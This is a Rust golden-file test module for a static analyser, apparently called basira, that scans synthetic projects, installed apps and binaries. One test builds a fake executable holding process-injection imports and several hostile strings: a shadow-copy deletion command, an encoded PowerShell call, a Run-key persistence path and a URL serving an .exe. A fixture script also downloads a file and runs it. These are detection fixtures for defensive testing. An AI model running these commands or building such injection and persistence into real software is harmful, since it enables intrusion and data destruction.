//! Compares whole answers with saved ones, so that a small change anywhere in the
//! engine shows up. The saved answers are in `tests/golden` and were read by a person.
//!
//! After a change that is meant to be there, save them again with
//! `BASIRA_GOLDEN=save cargo test -p basira-core --lib golden`, and read the difference.

use crate::study::{Subject, features, markdown, sources, steps, study};
use crate::testfiles::{Pe, elf, mach_o};
use crate::{Options, analyze_bytes, folder};
use serde_json::Value;
use std::fs;
use std::path::Path;

/// Leaves out what is different on each computer or each run.
fn settle(value: &mut Value, folder: &str) {
    match value {
        Value::Object(map) => {
            for name in ["elapsed_ms", "basira_version", "path_on_disk"] {
                map.remove(name);
            }
            map.values_mut().for_each(|v| settle(v, folder));
        }
        Value::Array(list) => list.iter_mut().for_each(|v| settle(v, folder)),
        Value::String(text) if text.contains(folder) => *text = text.replace(folder, "FOLDER"),
        _ => {}
    }
}

fn check(name: &str, text: &str) {
    let path = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("tests/golden")
        .join(name);
    if std::env::var_os("BASIRA_GOLDEN").is_some_and(|v| v == "save") {
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, text).unwrap();
        return;
    }
    let saved = fs::read_to_string(&path)
        .unwrap_or_default()
        .replace("\r\n", "\n");
    for (number, (now, before)) in text.lines().zip(saved.lines()).enumerate() {
        assert_eq!(now, before, "{name}, line {}", number + 1);
    }
    assert_eq!(text.lines().count(), saved.lines().count(), "{name}");
}

fn check_folder(name: &str, files: &[(&str, Vec<u8>)]) {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join(name);
    for (path, data) in files {
        let path = root.join(path);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, data).unwrap();
    }
    let options = Options::default();
    let limits = folder::Limits::default();
    let report = folder::scan_folder(&root, &options, &limits, &|_, _| {}).unwrap();
    let list = features::load(None).unwrap();
    let study = study(Subject::Folder(&report), &list, false).unwrap();
    let place = root.to_string_lossy().into_owned();
    let mut both = serde_json::json!({ "folder": report, "study": study });
    settle(&mut both, &place);
    let mut text = serde_json::to_string_pretty(&both).unwrap();
    text += "\n\n";
    text += &markdown::folder(&report);
    text += &markdown::blueprint(&study, "It keeps things tidy");
    for step in steps::steps(&study, "") {
        text += &format!("\n\n=== {}\n{}", step.title, step.text);
    }
    check(&format!("{name}.txt"), &text.replace(&place, "FOLDER"));
}

fn texts(files: &[(&'static str, &str)]) -> Vec<(&'static str, Vec<u8>)> {
    files
        .iter()
        .map(|f| (f.0, f.1.as_bytes().to_vec()))
        .collect()
}

#[test]
fn a_project_in_many_languages() {
    check_folder(
        "many-languages",
        &texts(&[
            (
                "README.md",
                "# Tidy Shelf\n\nTidy Shelf sorts your books and lends them to friends.\n\n## Features\n\n- Finds a book by its cover\n- Prints labels\n",
            ),
            (
                "LICENSE",
                "MIT License\n\nCopyright (c) 2026 Somebody\n\nPermission is hereby granted, free of charge, to any person obtaining a copy\n",
            ),
            (
                "package.json",
                r#"{"name":"tidy-shelf","description":"Sorts books on a shelf.","license":"MIT","main":"./web/main.js","bin":{"shelf":"web/cli.js"},"scripts":{"start":"node web/main.js","test":"node --test"},"dependencies":{"express":"^4.19.0","ws":"8.1.0"},"devDependencies":{"vite":"^5.0.0"}}"#,
            ),
            (
                "web/main.js",
                "// Starts the web server for the shelf.\nimport express from 'express'\nconst app = express()\napp.get('/books/:id', show)\napp.post('/books', add)\nexport function show(request, answer) { answer.json({}) }\nexport class Shelf {}\nconst port = process.env.SHELF_PORT\nfetch('https://covers.example.org/v2/search')\napp.listen(port)\n",
            ),
            (
                "web/cli.js",
                "#!/usr/bin/env node\n// Reads what was typed after shelf.\nconst words = process.argv\nconsole.log('Usage: shelf [options]')\n",
            ),
            ("web/style.css", "body { color: teal }\n"),
            (
                "tools/count.py",
                "# Counts the lines of every shelf. It is only for the makers.\nif __name__ == '__main__':\n    print(1)\n",
            ),
            (
                "engine/Cargo.toml",
                "[package]\nname = \"engine\"\nlicense = \"Apache-2.0\"\n[dependencies]\nserde = \"1\"\nrusqlite = { version = \"0.31\", features = [\"bundled\"] }\n",
            ),
            (
                "engine/src/main.rs",
                "//! Counts the books.\nuse std::env;\nmod count;\npub struct Counter;\npub enum Kind { Old, New }\nfn main() {\n    let place = env::var(\"SHELF_PLACE\");\n    count::all(place);\n}\n",
            ),
            (
                "engine/src/count.rs",
                "//! Adds up all shelves.\npub fn all(place: String) {\n    db.execute(\"CREATE TABLE IF NOT EXISTS shelves (id INTEGER)\");\n}\n#[test]\nfn adds_up() {}\n",
            ),
            (
                "labels/pyproject.toml",
                "[project]\nname = \"labels\"\ndescription = \"Prints labels.\"\ndependencies = [\"rich>=13\", \"requests==2.32\"]\n[project.scripts]\nlabels = \"labels.main:run\"\n",
            ),
            (
                "labels/labels/main.py",
                "\"\"\"Prints one label for each book.\"\"\"\nimport argparse\nimport os\n\nclass Label:\n    pass\n\ndef run():\n    parser = argparse.ArgumentParser()\n    parser.add_argument('--size', help='How large a label is')\n    parser.add_argument('--colour', help='The colour of the frame')\n    os.environ['LABEL_PRINTER']\n\nif __name__ == '__main__':\n    run()\n",
            ),
            (
                "labels/tests/test_main.py",
                "def test_run():\n    assert True\n",
            ),
            (
                "lend/go.mod",
                "module example.org/lend\ngo 1.22\nrequire github.com/gorilla/mux v1.8.0\n",
            ),
            (
                "lend/main.go",
                "// Package main lends books to friends.\npackage main\n\nimport \"os\"\n\ntype Friend struct{}\n\nfunc main() { os.Getenv(\"LEND_KEY\") }\n\nfunc Lend(f Friend) {}\n",
            ),
            (
                "desk/Desk.csproj",
                "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><OutputType>WinExe</OutputType><UseWPF>true</UseWPF></PropertyGroup><ItemGroup><PackageReference Include=\"Serilog\" Version=\"3.1.1\" /></ItemGroup></Project>",
            ),
            (
                "desk/Program.cs",
                "// Opens the window at the desk.\nnamespace Desk;\npublic class Program { public static void Main() { new NotifyIcon(); } }\n",
            ),
            (
                "Makefile",
                "build:\n\tcargo build\n\ncheck: build\n\tnode --test\n",
            ),
            (
                "Dockerfile",
                "FROM node:22\nEXPOSE 8080\nCMD [\"node\", \"web/main.js\"]\n",
            ),
            (
                "docs/plan.md",
                "# Plan\n\nLater the shelf will also hold films.\n",
            ),
            ("node_modules/ws/index.js", "desktopCapturer.getSources()"),
        ]),
    );
}

#[test]
fn an_installed_app() {
    let window: &[(&str, &[&str])] = &[
        (
            "USER32.dll",
            &["CreateWindowExW", "RegisterHotKey", "SetClipboardData"],
        ),
        ("SHELL32.dll", &["Shell_NotifyIconW", "ShellExecuteW"]),
        ("WINHTTP.dll", &["WinHttpOpen", "WinHttpConnect"]),
        ("ADVAPI32.dll", &["RegSetValueExW", "CryptEncrypt"]),
    ];
    let words = b"Software\\Orchard\\Settings\0https://api.orchard.example.org/v3/trees\0Plant a new tree in the orchard\0The orchard has no trees yet.\0orchard.exe --water\0%APPDATA%\\Orchard\\trees.db\0SQLite format 3\0C:\\Users\\Public\\orchard.log\0";
    let main = Pe {
        imports: window,
        text: words,
        ..Pe::default()
    }
    .build();
    let small = Pe::default().build();
    let asar = sources::build_asar(&[
        (
            "package.json",
            br#"{"name":"orchard-panel","version":"2.1.0","main":"main.js"}"#.as_slice(),
        ),
        (
            "main.js",
            b"autoUpdater.checkForUpdates();new Tray(icon);say('Water every tree in the orchard')"
                .as_slice(),
        ),
        (
            "node_modules/ws/package.json",
            br#"{"name":"ws","version":"8.1.0","license":"MIT"}"#.as_slice(),
        ),
    ]);
    let packed = Pe {
        text: &noise(9000),
        text_name: b"UPX1",
        ..Pe::default()
    }
    .build();
    check_folder(
        "Orchard",
        &[
            ("Orchard.exe", main),
            ("unins000.exe", small.clone()),
            ("avcodec-60.dll", small.clone()),
            ("Qt6Core.dll", small.clone()),
            ("sqlite3.dll", small.clone()),
            ("vcruntime140.dll", small.clone()),
            ("tools/packed.exe", packed),
            ("Trees.Core.dll", small.clone()),
            ("Trees.Core.runtimeconfig.json", b"{}".to_vec()),
            ("helper/crashpad_handler.exe", small),
            ("panel/resources/app.asar", asar),
            (
                "lang/en.json",
                br#"{"water":"Water every tree in the orchard"}"#.to_vec(),
            ),
            (
                "readme.txt",
                b"Orchard helps you look after fruit trees.\r\n".to_vec(),
            ),
            (
                "LICENSE.txt",
                b"Apache License\nVersion 2.0, January 2004\n".to_vec(),
            ),
        ],
    );
}

/// The same "random" bytes every time.
fn noise(len: usize) -> Vec<u8> {
    let mut x = 0x1234_5678u32;
    let next = |_| {
        x ^= x << 13;
        x ^= x >> 17;
        x ^= x << 5;
        x as u8
    };
    (0..len).map(next).collect()
}

#[test]
fn single_files_of_many_kinds() {
    let injector: &[(&str, &[&str])] = &[
        (
            "KERNEL32.dll",
            &[
                "OpenProcess",
                "VirtualAllocEx",
                "WriteProcessMemory",
                "CreateRemoteThread",
                "IsDebuggerPresent",
            ],
        ),
        ("USER32.dll", &["GetAsyncKeyState"]),
    ];
    let texts = b"http://192.0.2.7/a.exe\0vssadmin delete shadows /all /quiet\0powershell -enc SQBFAFgA\0someone@example.org\0HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\0";
    let files: [(&str, Vec<u8>); 9] = [
        ("plain.exe", Pe::default().build()),
        (
            "busy.pdf.exe",
            Pe {
                imports: injector,
                text: texts,
                overlay: &noise(5000),
                text_flags: 0xe000_0020,
                ..Pe::default()
            }
            .build(),
        ),
        (
            "signed.dll",
            Pe {
                certificate: true,
                ..Pe::default()
            }
            .build(),
        ),
        ("tool", elf()),
        ("tool-mac", mach_o()),
        (
            "run.ps1",
            b"Invoke-WebRequest https://example.org/x -OutFile x\nStart-Process x\n".to_vec(),
        ),
        (
            "notes.txt",
            "Just a few words.\nكلام عربي\n".as_bytes().to_vec(),
        ),
        ("picture.jpg", Pe::default().build()),
        ("random.bin", noise(20_000)),
    ];
    let reports = files.iter().map(|(name, data)| {
        let mut report =
            serde_json::to_value(analyze_bytes(name, data, &Options::default())).unwrap();
        settle(&mut report, "\0");
        report
    });
    let all = Value::Array(reports.collect());
    check("files.txt", &serde_json::to_string_pretty(&all).unwrap());
}
